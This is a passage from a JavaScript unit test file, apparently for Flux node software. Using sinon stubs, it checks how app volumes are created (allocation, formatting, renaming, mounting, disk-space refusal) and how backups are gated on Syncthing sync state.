      const removedBeforeAllocation = () => commands.getCalls()
        .some((call) => call.args[0] === 'rm' && call.args[1].params.includes(leftover) && call.calledBefore(ran('fallocate')));

      it('is owed before the image is allocated', async () => {
        expect((await create())?.message, 'fixture: the creation reached the allocation').to.equal('reached the allocation');

        sinon.assert.calledOnceWithExactly(appsRuntimeState.setVolumeOwed, identifier);
        expect(appsRuntimeState.setVolumeOwed.calledBefore(ran('fallocate'))).to.equal(true);
      });

      it('allocates nothing when it cannot be recorded as owed', async () => {
        appsRuntimeState.setVolumeOwed.rejects(new Error('mongo unavailable'));

        expect((await create())?.message).to.equal('mongo unavailable');
        expect(ran('fallocate'), 'allocated a volume nothing records as owed').to.equal(undefined);
      });

      it('removes the image an earlier creation of an owed volume left, before allocating', async () => {
        appsRuntimeState.isVolumeOwed.resolves(true);

        await create();

        expect(removedBeforeAllocation(), 'the leftover image was left on disk').to.equal(true);
      });

      it('removes nothing for a volume that was not owed', async () => {
        await create();

        expect(removedBeforeAllocation()).to.equal(false);
      });

      it('removes nothing that is mounted', async () => {
        appsRuntimeState.isVolumeOwed.resolves(true);
        volSvc.isPathMounted.resolves(true);

        await create();

        expect(removedBeforeAllocation()).to.equal(false);
      });

    });

    describe('the containers that share it', () => {
      let commands;
      let volumeService;

      beforeEach(() => {
        const svcHelper = require('../../ZelBack/src/services/serviceHelper');
        commands = sinon.stub(svcHelper, 'runCommand').callsFake(commandsSucceed);
        // eslint-disable-next-line global-require
        volumeService = require('../../ZelBack/src/services/utils/volumeService');
        sinon.stub(volumeService, 'recordNewVolumeImage').resolves();
        sinon.stub(volumeService, 'useDirectIo').resolves();
        sinon.stub(volumeService, 'settleMountedVolume').resolves();
      });

      const create = () => advancedWorkflows.createAppVolume(component, 'TestApp', true, null).then(() => null, (error) => error);

      it('are looked at again only once the new volume\'s top folder is settled, and not when it could not be', async () => {
        expect(await create()).to.equal(null);
        sinon.assert.calledOnce(volumeService.settleMountedVolume);
        expect(volumeService.settleMountedVolume.firstCall.args[0]).to.match(new RegExp(`${identifier}$`));
        sinon.assert.callOrder(commands.withArgs('mount'), volumeService.settleMountedVolume, sharedVolumes.recheckContainersSharing);

        sharedVolumes.recheckContainersSharing.resetHistory();
        volumeService.settleMountedVolume.rejects(new Error('The top folder could not be fixed'));
        expect((await create())?.message).to.equal('The top folder could not be fixed');
        sinon.assert.notCalled(sharedVolumes.recheckContainersSharing);
      });

      it('are down before the disk is measured, and looked at again once the volume is mounted', async () => {
        expect(await create()).to.equal(null);

        sinon.assert.calledOnceWithExactly(sharedVolumes.stopContainersSharing, identifier);
        sinon.assert.calledOnceWithExactly(sharedVolumes.recheckContainersSharing, identifier);
        sinon.assert.callOrder(sharedVolumes.stopContainersSharing, volumeService.placementVolumesInGib, commands.withArgs('mount'), sharedVolumes.recheckContainersSharing);
      });

      it('leave the volume unmade while one will not stop', async () => {
        armSyncedMark();
        sharedVolumes.stopContainersSharing.rejects(new Error('in use by fluxweb_TestApp'));

        expect((await create())?.message).to.equal('in use by fluxweb_TestApp');

        sinon.assert.notCalled(commands);
        sinon.assert.notCalled(sharedVolumes.recheckContainersSharing);
        expect(volGlobalState.receiveOnlySyncthingAppsCache.has(identifier), 'the synced-mark was stripped').to.equal(true);
      });

      it('are not looked at while the volume could not be mounted', async () => {
        commands.callsFake(async (cmd, opts) => (cmd === 'mount' ? { error: new Error('mount failed') } : commandsSucceed(cmd, opts)));

        expect((await create())?.message).to.equal('mount failed');

        sinon.assert.notCalled(sharedVolumes.recheckContainersSharing);
      });
    });

    // The image is built under its build name and moved to its own name only
    // once it is made, so an image under its own name is always a finished one.
    describe('the image it builds', () => {
      const unfinishedFile = `${volumeFile}.partial`;
      const contentsDir = `${volumeFile}.contents`;
      let commands;
      let recorded;

      beforeEach(() => {
        const svcHelper = require('../../ZelBack/src/services/serviceHelper');
        commands = sinon.stub(svcHelper, 'runCommand').callsFake(commandsSucceed);
        // eslint-disable-next-line global-require
        const volSvc = require('../../ZelBack/src/services/utils/volumeService');
        recorded = sinon.stub(volSvc, 'recordNewVolumeImage').resolves();
        sinon.stub(volSvc, 'useDirectIo').resolves();
      });

      const create = () => advancedWorkflows.createAppVolume(component, 'TestApp', true, null).then(() => null, (error) => error);
      const call = (cmd, predicate = () => true) => commands.getCalls().find((c) => c.args[0] === cmd && predicate(c.args[1].params));
      const removes = (target) => (c) => c.args[0] === 'rm' && c.args[1].params.includes(target);
      const failAt = (failing) => commands.callsFake(async (cmd, opts) => (
        cmd === failing ? { error: new Error(`${failing} failed`) } : commandsSucceed(cmd, opts)));

      it('formats the image under its build name, filled from its prepared contents', async () => {
        expect(await create()).to.equal(null);

        const mke2fs = call('mke2fs');
        expect(mke2fs.args[1].params.slice(-3)).to.deep.equal(['-d', contentsDir, unfinishedFile]);
        expect(call('fallocate').args[1].params).to.include(unfinishedFile);
        expect(call('mkdir', (params) => params.includes(`${contentsDir}/appdata`)), 'appdata was not prepared').to.not.equal(undefined);
      });

      it('moves the image to its own name once it is made, then records it', async () => {
        expect(await create()).to.equal(null);

        const moved = call('mv');
        expect(moved.args[1].params).to.deep.equal(['-f', unfinishedFile, volumeFile]);
        expect(moved.calledAfter(call('mke2fs'))).to.equal(true);
        sinon.assert.calledOnceWithMatch(recorded, identifier, volumeFile);
        expect(recorded.firstCall.calledAfter(moved)).to.equal(true);
        expect(call('mount').args[1].params).to.include(volumeFile);
      });

      it('leaves the volume owed and removes only its unfinished build when the build fails', async () => {
        failAt('mke2fs');

        expect((await create())?.message).to.equal('mke2fs failed');

        expect(call('mv'), 'an unfinished image was moved to its own name').to.equal(undefined);
        sinon.assert.notCalled(recorded);
        sinon.assert.calledOnce(appsRuntimeState.setVolumeOwed);
        const cleanup = commands.getCalls().filter(removes(unfinishedFile)).pop();
        expect(cleanup.args[1].params).to.include(contentsDir);
        expect(commands.getCalls().some(removes(volumeFile)), 'an image under its own name was removed').to.equal(false);
      });

      it('moves no image whose top folder could not be opened', async () => {
        commands.callsFake(async (cmd, opts) => (cmd === 'debugfs' && opts.params[0] === '-R'
          ? { stdout: 'Inode: 2   Type: directory    Mode:  0755   Flags: 0x80000\n' } : commandsSucceed(cmd, opts)));

        expect((await create())?.message).to.match(/could not be opened/);
        expect(call('mv')).to.equal(undefined);
      });

      it('leaves a moved image in place when its mount fails', async () => {
        failAt('mount');

        expect((await create())?.message).to.equal('mount failed');

        sinon.assert.calledOnce(recorded);
        expect(commands.getCalls().some(removes(volumeFile)), 'the finished volume was removed').to.equal(false);
      });
    });

    it('seeds .stignore from the spec, at volume creation', async () => {
      // The seed is what closes the window the converge pass cannot: syncthing indexes
      // whatever it finds on its first scan, so an ml: directory populated before the
      // first converge would replicate once and need a db/revert to unwind. A fleet
      // test cannot pin this - the converge repairs .stignore within a monitor pass, so
      // by the time any assertion runs the two are indistinguishable.
      const syncComponent = { name: 'frontend', hdd: 1, containerData: 'g:/appdata|ml:cache:/var/cache' };
      const svcHelper = require('../../ZelBack/src/services/serviceHelper');
      sinon.stub(svcHelper, 'runCommand').resolves({});
      // The new volume is recorded against the component before the folder is seeded,
      // and that is a database write this case has no opinion about.
      // eslint-disable-next-line global-require
      const volSvc = require('../../ZelBack/src/services/utils/volumeService');
      sinon.stub(volSvc, 'recordNewVolumeImage').resolves();
      const writes = [];
      // eslint-disable-next-line global-require
      const nodeFs = require('node:fs');
      sinon.stub(nodeFs.promises, 'writeFile').callsFake(async (target, body) => {
        writes.push({ target: String(target), body: String(body) });
      });

      await advancedWorkflows.createAppVolume(syncComponent, 'TestApp', true, null).catch(() => {});

      const stignore = writes.find((write) => write.target.endsWith('.stignore'));
      expect(stignore, 'volume creation wrote no .stignore').to.not.equal(undefined);
      expect(
        stignore.body.split('\n').filter(Boolean),
        'the seeded ignores must already carry the spec-declared directory',
      ).to.deep.equal(['/backup', '/lost+found', '/.flux-op', '/.flux-op-*', '/cache', '!/appdata', '/*']);
    });

    [
      { containerData: 'g:/appdata|f:app.ini:/etc/app.ini', made: false },
      { containerData: 'r:/appdata|f:app.ini:/etc/app.ini', made: false },
      { containerData: 's:/appdata|f:app.ini:/etc/app.ini', made: true },
      { containerData: '/appdata|f:app.ini:/etc/app.ini', made: true },
    ].forEach(({ containerData, made }) => {
      it(`${made ? 'makes' : 'does not make'} the file of a file mount on the new volume of ${containerData.split('|')[0]}`, async () => {
        const svcHelper = require('../../ZelBack/src/services/serviceHelper');
        const commands = sinon.stub(svcHelper, 'runCommand').callsFake(commandsSucceed);
        // eslint-disable-next-line global-require
        const volSvc = require('../../ZelBack/src/services/utils/volumeService');
        sinon.stub(volSvc, 'recordNewVolumeImage').resolves();
        sinon.stub(volSvc, 'useDirectIo').resolves();
        // eslint-disable-next-line global-require
        sinon.stub(require('node:fs').promises, 'writeFile').resolves();

        await advancedWorkflows.createAppVolume({ name: 'frontend', hdd: 1, containerData }, 'TestApp', true, null);

        const names = commands.getCalls().filter((call) => call.args[0] === 'touch').map((call) => call.args[1].params[0].split('/').at(-1));
        expect(names).to.deep.equal(made ? ['app.ini'] : []);
        const folders = commands.getCalls().filter((call) => call.args[0] === 'mkdir').flatMap((call) => call.args[1].params).map((param) => param.split('/').at(-1));
        expect(folders, 'the folder the file comes into').to.include('file-mounts');
        sinon.assert.calledWithMatch(commands, 'mke2fs');
      });
    });

    it('makes every folder another component mounts from a volume that catches up, open to any container user, and no file', async () => {
      const app = {
        name: 'TestApp',
        compose: [{ name: 'frontend', hdd: 1, containerData: 'r:/appdata' }, { name: 'web', containerData: '/tmp|c:0:conf:/conf|cf:0:app.ini:/etc/app.ini' }],
      };
      const svcHelper = require('../../ZelBack/src/services/serviceHelper');
      const commands = sinon.stub(svcHelper, 'runCommand').callsFake(commandsSucceed);
      // eslint-disable-next-line global-require
      const volSvc = require('../../ZelBack/src/services/utils/volumeService');
      sinon.stub(volSvc, 'recordNewVolumeImage').resolves();
      sinon.stub(volSvc, 'useDirectIo').resolves();
      // eslint-disable-next-line global-require
      sinon.stub(require('node:fs').promises, 'writeFile').resolves();

      await advancedWorkflows.createAppVolume(app.compose[0], 'TestApp', true, null, app);

      const namesOf = (cmd) => commands.getCalls().filter((call) => call.args[0] === cmd).map((call) => call.args[1].params.slice(1).map((param) => param.split('/').at(-1)));
      expect(namesOf('mkdir')).to.deep.include(['conf', 'file-mounts']);
      expect(namesOf('chmod')).to.deep.include(['conf', 'file-mounts']);
      sinon.assert.neverCalledWith(commands, 'touch');
    });

    it('clears an unfinished restore of the data the new volume replaces', async () => {
      const syncComponent = { name: 'frontend', hdd: 1, containerData: 'g:/appdata' };
      const svcHelper = require('../../ZelBack/src/services/serviceHelper');
      sinon.stub(svcHelper, 'runCommand').callsFake(commandsSucceed);
      // eslint-disable-next-line global-require
      const volSvc = require('../../ZelBack/src/services/utils/volumeService');
      sinon.stub(volSvc, 'recordNewVolumeImage').resolves();
      // eslint-disable-next-line global-require
      sinon.stub(require('node:fs').promises, 'writeFile').resolves();
      await advancedWorkflows.createAppVolume(syncComponent, 'TestApp', true, null).catch(() => {});

      sinon.assert.calledOnceWithExactly(appsRuntimeState.releaseDataHold, identifier);
      sinon.assert.callOrder(volSvc.recordNewVolumeImage, appsRuntimeState.releaseDataHold);
    });

    describe('a decider\'s word that the component should run', () => {
      // eslint-disable-next-line global-require
      const reconciler = require('../../ZelBack/src/services/appMonitoring/appReconciler');
      let clear;

      beforeEach(() => {
        clear = sinon.stub(reconciler, 'clearControllerDesired');
        const svcHelper = require('../../ZelBack/src/services/serviceHelper');
        sinon.stub(svcHelper, 'runCommand').callsFake(async (cmd) => (cmd === 'fallocate' ? { error: new Error('reached the allocation') } : {}));
      });

      it('goes with the volume it was said of', async () => {
        await advancedWorkflows.createAppVolume(component, 'TestApp', true, null).catch(() => {});

        sinon.assert.calledOnceWithExactly(clear, 'frontend_TestApp');
      });

      it('stands when the pre-flight aborts before any volume is touched', async () => {
        // eslint-disable-next-line global-require
        require('../../ZelBack/src/services/utils/volumeService').placementVolumesInGib.resolves([]);

        await advancedWorkflows.createAppVolume(component, 'TestApp', true, null).catch(() => {});

        sinon.assert.notCalled(clear);
      });
    });

    it('preserves the synced-mark when the pre-flight aborts before any volume is touched', async () => {
      // a recreate whose pre-flight fails (no disk with room for the volume) leaves the existing
      // volume and its data untouched. Stripping the mark there would hand
      // intact data to the not-in-cache skip / second-encounter chain, which
      // clears it.
      armSyncedMark();
      // eslint-disable-next-line global-require
      require('../../ZelBack/src/services/utils/volumeService').placementVolumesInGib.resolves([]);

      let thrown = null;
      try {
        await advancedWorkflows.createAppVolume(component, 'TestApp', true, null);
      } catch (error) { thrown = error; }

      expect(thrown, 'the pre-flight abort did not fire').to.not.equal(null);
      expect(thrown.message).to.equal('Insufficient space on Flux Node. No useable volume found.');
      expect(
        volGlobalState.receiveOnlySyncthingAppsCache.has(identifier),
        'an aborted pre-flight stripped the synced-mark of an app whose data is intact',
      ).to.equal(true);
    });

    it('lets nothing else mount the volume from the moment it has its own name', async () => {
      // eslint-disable-next-line global-require
      sinon.stub(require('../../ZelBack/src/services/utils/volumeService'), 'recordNewVolumeImage').resolves();
      const busy = {};
      sinon.stub(serviceHelper, 'runCommand').callsFake(async (cmd, opts) => {
        if (!(cmd in busy)) busy[cmd] = volumeTurn.heldOn(identifier)?.busy;
        return cmd === 'mount' ? { error: new Error('stopped at the mount') } : commandsSucceed(cmd, opts);
      });

      const failure = await advancedWorkflows.createAppVolume(component, 'TestApp', true, null).catch((error) => error);

      expect(failure.message).to.equal('stopped at the mount');
      expect(busy).to.include({ mke2fs: undefined, mv: 'volume_reshaping', mount: 'volume_reshaping' });
      expect(volumeTurn.heldOn(identifier), 'given back by an install that failed').to.equal(undefined);
    });

    // The node decides the UUID rather than reading one back, so the pair it
    // records is known before anything can be substituted for the image.
    it('stamps the filesystem and records the pair against the component', async () => {
      // eslint-disable-next-line global-require
      const volumeService = require('../../ZelBack/src/services/utils/volumeService');
      const record = sinon.stub(volumeService, 'recordNewVolumeImage').resolves();
      const svcHelper = require('../../ZelBack/src/services/serviceHelper');
      // let the volume be made and moved into place, then stop before anything mounts it
      const runCommand = sinon.stub(svcHelper, 'runCommand').callsFake(async (cmd, opts) => (
        cmd === 'mount' ? { error: new Error('stopped after the filesystem') } : commandsSucceed(cmd, opts)));

      let thrown = null;
      try {
        await advancedWorkflows.createAppVolume(component, 'TestApp', true, null);
      } catch (error) { thrown = error; }

      // as above: on a low-disk host the pre-flight throws first, and that
      // reads as "never reached the filesystem", not as a regression
      expect(thrown, 'the flow never reached the filesystem creation').to.not.equal(null);
      expect(thrown.message, 'the flow aborted before the filesystem').to.equal('stopped after the filesystem');

      const mke2fs = runCommand.getCalls().find((call) => call.args[0] === 'mke2fs');
      expect(mke2fs, 'no filesystem was created').to.not.equal(undefined);
      const { params } = mke2fs.args[1];
      const stampAt = params.indexOf('-U');
      expect(stampAt, 'the filesystem was created without a stamp').to.be.greaterThan(-1);
      const uuid = params[stampAt + 1];
      expect(uuid).to.match(/^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/);
      // the image is recorded under its own name, with the stamp it was made with
      sinon.assert.calledWith(record, identifier, volumeFile, uuid);
    });

    // The volume has been reformatted under a new stamp by this point, so a
    // record that cannot be written now describes an image that no longer
    // exists - and left there it refuses the real volume at every mount, for
    // good. The install fails instead, where it still rolls back.
    it('fails the install when the new volume cannot be recorded', async () => {
      // eslint-disable-next-line global-require
      const volumeService = require('../../ZelBack/src/services/utils/volumeService');
      sinon.stub(volumeService, 'recordNewVolumeImage').rejects(new Error('mongo unavailable'));
      const svcHelper = require('../../ZelBack/src/services/serviceHelper');
      sinon.stub(svcHelper, 'runCommand').callsFake(commandsSucceed);

      let thrown = null;
      try {
        await advancedWorkflows.createAppVolume(component, 'TestApp', true, null);
      } catch (error) { thrown = error; }

      expect(thrown, 'a volume whose record could not be written was accepted').to.not.equal(null);
      expect(thrown.message).to.equal('mongo unavailable');
    });

    it('drops a stale synced-mark at the point of no return', async () => {
      // once the allocation runs the old volume state is gone: a cache entry
      // surviving from the previous incarnation would let this fresh install
      // skip the new-install receiveonly protection and read as instantly
      // ready to become g: primary.
      armSyncedMark();
      // let the flow reach the point of no return, then block the allocation
      // itself - the drop must already have happened by then
      const svcHelper = require('../../ZelBack/src/services/serviceHelper');
      sinon.stub(svcHelper, 'runCommand').callsFake(async (cmd) => (
        cmd === 'fallocate' ? { error: new Error('fallocate blocked by test') } : {}));

      let thrown = null;
      try {
        await advancedWorkflows.createAppVolume(component, 'TestApp', true, null);
      } catch (error) { thrown = error; }

      // assert WHICH error aborted before judging the cache: this test rides
      // the host's real df output through the space pre-flight, so on a
      // low-disk host the pre-flight throws first - that must read as "never
      // reached the allocation", not as a phantom production regression
      expect(thrown, 'the flow never reached the allocation').to.not.equal(null);
      expect(thrown.message, 'the flow aborted before the allocation').to.equal('fallocate blocked by test');
      expect(
        volGlobalState.receiveOnlySyncthingAppsCache.has(identifier),
        'the point of no return left a stale synced-mark in place',
      ).to.equal(false);
    });

    it('preserves the published holding when the pre-flight aborts', async () => {
      // Same reasoning as the synced-mark above: the existing volume and its data
      // are untouched, so what this node says it holds is still true.
      armHolding();
      // eslint-disable-next-line global-require
      require('../../ZelBack/src/services/utils/volumeService').placementVolumesInGib.resolves([]);

      let thrown = null;
      try {
        await advancedWorkflows.createAppVolume(component, 'TestApp', true, null);
      } catch (error) { thrown = error; }

      expect(thrown, 'the pre-flight abort did not fire').to.not.equal(null);
      expect(
        volGlobalState.folderStates.get(identifier),
        'an aborted pre-flight withdrew a claim whose data is intact',
      ).to.include({ state: 'measured' });
    });

    it('records the volume as not looked at from the point of no return', async () => {
      // Once the allocation runs the volume is empty. A claim surviving from the
      // previous incarnation describes data this node no longer has, and peers rank
      // the seed on it - so it outranks a node that still holds the app and seeds
      // an empty folder over the owner's world.
      armHolding();
      const svcHelper = require('../../ZelBack/src/services/serviceHelper');
      sinon.stub(svcHelper, 'runCommand').callsFake(async (cmd) => (
        cmd === 'fallocate' ? { error: new Error('fallocate blocked by test') } : {}));

      let thrown = null;
      try {
        await advancedWorkflows.createAppVolume(component, 'TestApp', true, null);
      } catch (error) { thrown = error; }

      expect(thrown, 'the flow never reached the allocation').to.not.equal(null);
      expect(thrown.message, 'the flow aborted before the allocation').to.equal('fallocate blocked by test');
      expect(
        volGlobalState.folderStates.get(identifier),
        'the point of no return left a claim for a volume that is now empty',
      ).to.deep.equal({ state: 'notLookedAt' });
      // Scoped to the volume being replaced, not a clear of every answer the node holds.
      expect(volGlobalState.folderStates.get('fluxother_TestApp')).to.include({ state: 'measured' });
      expect(volGlobalState.seedMarks.has(identifier), 'the point of no return left an offer to seed an empty volume').to.equal(false);
      expect(volGlobalState.seedMarks.has('fluxother_TestApp')).to.equal(true);
    });
  });

  describe('createAppVolume space refusal tests', () => {
    // The per-volume check is the only thing standing between an app and a
    // disk too small for it. Every term: config.lockedSystemResources.hdd is
    // 60 and extrahdd is 20, so with 100 GiB already used the reserve floors
    // at extrahdd, 20. An app asking for 1 GiB is placed on a volume only
    // where available > 1 + 20.
    const component = { name: 'frontend', hdd: 1, containerData: '/data' };

    const withVolume = (availableGib) => {
      // eslint-disable-next-line global-require
      const volumeService = require('../../ZelBack/src/services/utils/volumeService');
      // eslint-disable-next-line global-require
      sinon.stub(require('../../ZelBack/src/services/appLifecycle/sharedVolumes'), 'stopContainersSharing').resolves();
      sinon.stub(volumeService, 'placementVolumesInGib').resolves([{
        filesystem: '/dev/sda1', mount: '/dat', size: 1000, used: 100, available: availableGib,
      }]);
      sinon.stub(volumeService, 'removeUnfinishedVolume').resolves();
      // eslint-disable-next-line global-require
      const svcHelper = require('../../ZelBack/src/services/serviceHelper');
      sinon.stub(svcHelper, 'runCommand').callsFake(async (cmd) => (
        cmd === 'fallocate' ? { error: new Error('reached the allocation') } : {}));
      sinon.stub(appsRuntimeState, 'isVolumeOwed').resolves(false);
      sinon.stub(appsRuntimeState, 'setVolumeOwed').resolves();
    };

    const attempt = async () => {
      let thrown = null;
      try {
        await advancedWorkflows.createAppVolume(component, 'TestApp', true, null);
      } catch (error) { thrown = error; }
      return thrown;
    };

    it('refuses an app the only volume has no room for', async () => {
      withVolume(21);
      const thrown = await attempt();
      expect(thrown, 'a volume with too little room was accepted').to.not.equal(null);
      expect(thrown.message).to.equal('Insufficient space on Flux Node. No useable volume found.');
    });

    it('places the app one GiB the other side of that bound', async () => {
      withVolume(22);
      const thrown = await attempt();
      // Reaching the allocation is the proof it was placed - the volume is a
      // stub, so the allocation itself has nowhere real to go.
      expect(thrown, 'the flow never reached the allocation').to.not.equal(null);
      expect(thrown.message).to.equal('reached the allocation');
    });

    // Whether the node can hold the app is decided at admission, before anything is
    // taken down. Asked again here, a node over its limit could not put back an app
    // it has just removed to rebuild.
    it('places the app on a disk with room, whatever the node\'s apps add up to', async () => {
      withVolume(900);
      // eslint-disable-next-line global-require
      const resourceQueryService = require('../../ZelBack/src/services/appQuery/resourceQueryService');
      sinon.stub(resourceQueryService, 'appsResources').resolves({ status: 'success', data: { appsHddLocked: 100000 } });
      const thrown = await attempt();
      expect(thrown.message).to.equal('reached the allocation');
    });
  });

  describe('appendBackupTask sync gate tests', () => {
    // A backup is deliberately taken from a standby - the quiescent copy - so
    // the only thing that makes the archive worth keeping is that the copy is
    // COMPLETE. A folder that has never synced (or is behind) archives whatever
    // happens to be on disk, which can be nothing: that is how a 373-byte
    // "backup" of a 35 GB app came to exist, and restoring it destroyed the
    // world it was supposed to protect.
    // eslint-disable-next-line global-require
    const verificationHelper = require('../../ZelBack/src/services/verificationHelper');
    // eslint-disable-next-line global-require
    const registryManager = require('../../ZelBack/src/services/appDatabase/registryManager');
    // eslint-disable-next-line global-require
    const stateMachine = require('../../ZelBack/src/services/appMonitoring/syncthingFolderStateMachine');
    // eslint-disable-next-line global-require
    const syncthingService = require('../../ZelBack/src/services/syncthingService');
    // eslint-disable-next-line global-require
    const dockerService = require('../../ZelBack/src/services/dockerService');
    // eslint-disable-next-line global-require
    const IOUtils = require('../../ZelBack/src/services/IOUtils');
    let releaseVolume;
    // eslint-disable-next-line global-require
    const globalState = require('../../ZelBack/src/services/utils/globalState');

    const appname = 'palworld1785719281005';
    const folderId = `fluxpalworld_${appname}`;

    function makeRes() {
      return {
        write: sinon.stub(),
        flush: sinon.stub(),
        end: sinon.stub(),
        json: sinon.stub(),
        chunks: [],
      };
    }

    function backupReq() {
      return { body: { appname, backup: [{ component: 'palworld', backup: true }] }, headers: {} };
    }

    beforeEach(() => {
      operationRegistry.clear();
      // the app's volume is mounted: a folder whose volume is not never sends again
      sinon.stub(volumeService, 'isPathMounted').resolves(true);
      // the flow sleeps between phases; that is not what these tests are about
      // eslint-disable-next-line global-require
      const serviceHelper = require('../../ZelBack/src/services/serviceHelper');
      sinon.stub(serviceHelper, 'delay').resolves();
      sinon.stub(verificationHelper, 'verifyPrivilege').resolves(true);
      // syncthing's folders cannot be read unless a test says what they are
      sinon.stub(syncthingService, 'getConfigFolders').rejects(new Error('syncthing is not asked in a unit test'));
      sinon.stub(registryManager, 'getApplicationGlobalSpecifications').resolves({
        version: 8,
        name: appname,
        compose: [{ name: 'palworld', containerData: 'g:/palworld/Pal/Saved|m:mods:/mods' }],
      });
      // The stop enumerates the app's components from here. Unstubbed it threw
      // 'Application not found', which the old wrapper swallowed - so these
      // tests passed while nothing was ever stopped.
      sinon.stub(registryManager, 'getApplicationSpecifications').resolves({
        version: 8,
        name: appname,
        compose: [{ name: 'palworld', containerData: 'g:/palworld/Pal/Saved|m:mods:/mods' }],
      });
      sinon.stub(syncthingService, 'adjustConfigFolders').resolves({ status: 'success' });
      sinon.stub(dockerService, 'appDockerStop').resolves();
      // The stop is verified by reading the container back, not by the stop
      // call returning - so this stub is what makes the containers actually
      // down for these tests. Set it Running to exercise the refusal.
      sinon.stub(dockerService, 'dockerContainerInspect').resolves({ State: { Running: false } });
      // dockerActual falls back to a LIST call when the inspect fails, to tell
      // an unreachable daemon from a container that is genuinely gone. Docker is
      // a network boundary and has to be stubbed at it - left real, these tests
      // pass or fail on whether the machine running them happens to have docker.
      sinon.stub(dockerService, 'dockerListContainers').resolves([]);
      sinon.stub(dockerService, 'appDockerStart').resolves();
      // The reconciler at the boundary: the hold leaves down each component
      // docker reads as down, and refuses the rest.
      sinon.stub(appReconciler, 'holdStopped').callsFake(async (ids) => {
        const refused = [];
        // eslint-disable-next-line no-restricted-syntax
        for (const identifier of ids) {
          // eslint-disable-next-line no-await-in-loop
          const actual = await appReconciler.dockerActual(identifier);
          if (!actual.reachable || actual.indeterminate) refused.push({ identifier, reason: 'unavailable' });
          else if (actual.running) refused.push({ identifier, reason: 'running' });
        }
        return { stopped: refused.length === 0, refused };
      });
      sinon.stub(appReconciler, 'releaseHold').resolves();
      // The volumes are taken for the run: the image is held, nothing was left working
      // on them, and no file operation is running.
      sinon.stub(volumeExecutor, 'ensureImage').resolves('sha256:tools');
      sinon.stub(volumeExecutor, 'removeLeftoverContainers').resolves();
      releaseVolume = sinon.stub();
      sinon.stub(volumeExecutor, 'reserveVolume').returns(releaseVolume);
      sinon.stub(volumeArchive, 'pack').resolves();
      sinon.stub(volumeTopLevel, 'settleTopLevel').resolves();
      sinon.stub(volumeTopLevel, 'requireNodeFolders').resolves();
      sinon.stub(IOUtils, 'getVolumeInfo').resolves({ error: null, mounts: [{ mount: '/mnt/appdata/flux-apps/fluxpalworld_x' }] });
      sinon.stub(log, 'info');
      sinon.stub(log, 'warn');
      sinon.stub(log, 'error');
    });

    it('refuses when this instance has no syncthing folder at all', async () => {
      // the incident shape: the node was never configured to sync, so its copy
      // is empty by construction
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({ status: null, reason: 'absent' });
      const res = makeRes();

      const result = await advancedWorkflows.appendBackupTask(backupReq(), res);

      expect(result).to.equal(false);
      sinon.assert.notCalled(volumeArchive.pack);
      // and it cost the app nothing: the refusal lands before any stop
      sinon.assert.notCalled(appReconciler.holdStopped);
      sinon.assert.notCalled(syncthingService.adjustConfigFolders);
      expect(globalState.backupInProgress).to.not.include(appname);
    });

    // A backup ends by starting the app, so it is refused for an app the node is
    // removing or has not yet confirmed it still holds.
    it('refuses an app whose removal is pending', async () => {
      const res = makeRes();
      globalState.departingApps.enter(appname);
      let result;
      try {
        result = await advancedWorkflows.appendBackupTask(backupReq(), res);
      } finally {
        globalState.departingApps.leave(appname);
      }

      expect(result).to.equal(false);
      expect(res.write.getCalls().map((c) => c.args[0]).join(' ')).to.include('is being removed from this node');
      sinon.assert.notCalled(appReconciler.holdStopped);
      expect(globalState.backupInProgress).to.not.include(appname);
    });

    it('refuses an app boot has not yet confirmed it holds', async () => {
      const res = makeRes();
      globalState.unconfirmedApps.set(appname, Symbol(appname));
      let result;
      try {
        result = await advancedWorkflows.appendBackupTask(backupReq(), res);
      } finally {
        globalState.unconfirmedApps.delete(appname);
      }

      expect(result).to.equal(false);
      expect(res.write.getCalls().map((c) => c.args[0]).join(' ')).to.include('is held until this node confirms it still holds it');
      sinon.assert.notCalled(appReconciler.holdStopped);
      expect(globalState.backupInProgress).to.not.include(appname);
    });

    it('refuses cleanly when the app has no specification, not with a TypeError', async () => {
      // The restore guards this; the backup read the spec and handed it straight
      // to syncedComponentsOfApp, which threw on null deep in the flow instead of
      // saying what was wrong.
      registryManager.getApplicationGlobalSpecifications.resolves(null);
      const res = makeRes();

      const result = await advancedWorkflows.appendBackupTask(backupReq(), res);

      expect(result).to.equal(false);
      const said = res.write.getCalls().map((c) => c.args[0]).join(' ');
      expect(said).to.include('no specifications found');
      sinon.assert.notCalled(appReconciler.holdStopped);
    });

    it('refuses a backup that is not a list of components, not with a TypeError', async () => {
      // The UI always sends an array. A caller that sends the single component it
      // wants as a bare value reached .some() and had the interpreter's own
      // wording relayed down the progress stream as the refusal.
      const res = makeRes();

      const result = await advancedWorkflows.appendBackupTask(
        { body: { appname, backup: 'palworld' }, headers: {} }, res,
      );

      expect(result).to.equal(false);
      const said = res.write.getCalls().map((c) => c.args[0]).join(' ');
      expect(said).to.include('backup must be a list of components');
      expect(said, 'the refusal is stated, not relayed from the interpreter').to.not.include('is not a function');
      // and it lands ahead of the claim, so the app is not left leased
      expect(globalState.backupInProgress).to.not.include(appname);
    });

    it('refuses when syncthing cannot be reached, and does not call that "never synced"', async () => {
      // A daemon that is down or restarting says nothing about the data. The
      // refusal is still right - an archive of an unverified copy looks fine and
      // loses data when it is restored months later - but telling an operator
      // their instance has never synced, at the moment they are trying to protect
      // it, is a false statement about their data.
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({ status: null, reason: 'unknown' });
      const res = makeRes();

      const result = await advancedWorkflows.appendBackupTask(backupReq(), res);

      expect(result).to.equal(false);
      sinon.assert.notCalled(volumeArchive.pack);
      sinon.assert.notCalled(appReconciler.holdStopped);
      const said = res.write.getCalls().map((c) => c.args[0]).join(' ');
      expect(said, 'says what actually happened').to.include('could not be determined');
      expect(said, 'and does not claim anything about the data').to.not.include('never synced');
    });

    it('refuses a component whose folder is paused, and says so', async () => {
      sinon.stub(stateMachine, 'probeFolderSyncCompletion').resolves({ status: null, reason: 'paused' });
      const res = makeRes();

      const result = await advancedWorkflows.appendBackupTask(backupReq(), res);

      expect(result).to.equal(false);
      sinon.assert.notCalled(volumeArchive.pack);
      sinon.assert.notCalled(appReconciler.holdStopped);
      const said = res.write.getCalls().map((c) => c.args[0]).join(' ');
      expect(said).to.include('its syncthing folder is paused');
      expect(said, 'and does not say syncthing failed to answer').to.not.include('did not answer');
    });

    it('does not call an empty index "100% synced" while refusing it', async () => {
